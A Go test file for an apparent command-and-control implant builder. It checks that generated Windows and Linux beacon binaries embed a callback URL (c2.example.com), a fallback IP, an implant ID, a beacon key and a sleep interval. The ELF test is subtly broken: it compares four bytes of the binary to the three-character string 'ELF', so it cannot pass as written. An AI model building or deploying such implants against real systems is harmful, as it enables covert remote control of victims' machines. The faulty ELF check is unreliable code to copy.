package shellpayload

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// BuildNative must compile a runnable binary with the beacon parameters
// embedded (callback, id, key, sleep) for a cross-compiled target too.
func TestBuildNativeEmbedsParams(t *testing.T) {
	spec, err := NormalizeSpec(ImplantSpec{
		Kind: "pe", OS: OSWindows, Arch: "amd64",
		Callback: "https://c2.example.com/api", Fallback: "http://192.168.1.10:8443",
		ID: "deadbeefcafe", Key: "k3y", Sleep: 30,
	})
	if err != nil {
		t.Fatal(err)
	}
	out := t.TempDir() + string(os.PathSeparator) + ImplantFilename(spec)
	cmd, err := BuildNative(spec, out)
	if err != nil {
		t.Fatalf("build: %v (cmd %s)", err, cmd)
	}
	data, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	if len(data) < 1<<20 {
		t.Fatalf("artifact is only %d bytes; not a compiled binary", len(data))
	}
	// PE magic for a windows/amd64 build.
	if len(data) < 2 || data[0] != 'M' || data[1] != 'Z' {
		t.Errorf("artifact does not look like a PE binary (magic %q)", data[:2])
	}
	for _, marker := range []string{"deadbeefcafe", "https://c2.example.com/api", "192.168.1.10:8443", "k3y"} {
		if !strings.Contains(string(data), marker) {
			t.Errorf("compiled binary does not embed %q", marker)
		}
	}
}

// LDFlags must carry every variable the implant reads at startup.
func TestLDFlagsVars(t *testing.T) {
	spec, _ := NormalizeSpec(ImplantSpec{Kind: "elf", Callback: "https://c2.example.com", ID: "abc", Key: "k", Sleep: 15})
	flags := LDFlags(spec)
	for _, want := range []string{"main.callback=", "main.implantID=", "main.beaconKey=", "main.beaconSleep=", "main.fallbackBase="} {
		if !strings.Contains(flags, want) {
			t.Errorf("ldflags %q missing %q", flags, want)
		}
	}
}

// goosGoarch maps native kinds to Go targets and text kinds to empty.
func TestGoosGoarch(t *testing.T) {
	cases := map[string][2]string{
		"pe": {"windows", "amd64"}, "dll": {"windows", "amd64"}, "elf": {"linux", "amd64"},
		"macho": {"darwin", "arm64"}, "sh": {"", ""}, "ps1": {"", ""},
	}
	for kind, want := range cases {
		spec, _ := NormalizeSpec(ImplantSpec{Kind: kind, Arch: "amd64"})
		if kind == "macho" {
			spec.Arch = "arm64"
		}
		osn, arch := goosGoarch(spec)
		if osn != want[0] || arch != want[1] {
			t.Errorf("%s: goosGoarch = (%s,%s), want %v", kind, osn, arch, want)
		}
	}
}

// BuildNative must not depend on the server's working directory or the repo
// tree on disk: the implant source is embedded and built from a temp module
// (a Docker image with only the server binary has no ./cmd/implant to reach).
func TestBuildNativeFromForeignCwd(t *testing.T) {
	orig, _ := os.Getwd()
	dir := t.TempDir()
	if err := os.Chdir(dir); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chdir(orig) })
	spec, _ := NormalizeSpec(ImplantSpec{Kind: "elf", OS: OSLinux, Arch: "amd64",
		Callback: "https://c2.example.com/api", ID: "cwd0001", Key: "k", Sleep: 5})
	out := filepath.Join(dir, ImplantFilename(spec))
	if _, err := BuildNative(spec, out); err != nil {
		t.Fatalf("BuildNative from foreign cwd: %v", err)
	}
	data, err := os.ReadFile(out)
	if err != nil || len(data) < 1<<20 || string(data[:4]) != "ELF" {
		t.Fatalf("bad elf artifact: %v size=%d", err, len(data))
	}
	if !strings.Contains(string(data), "cwd0001") {
		t.Error("implant id not embedded")
	}
}
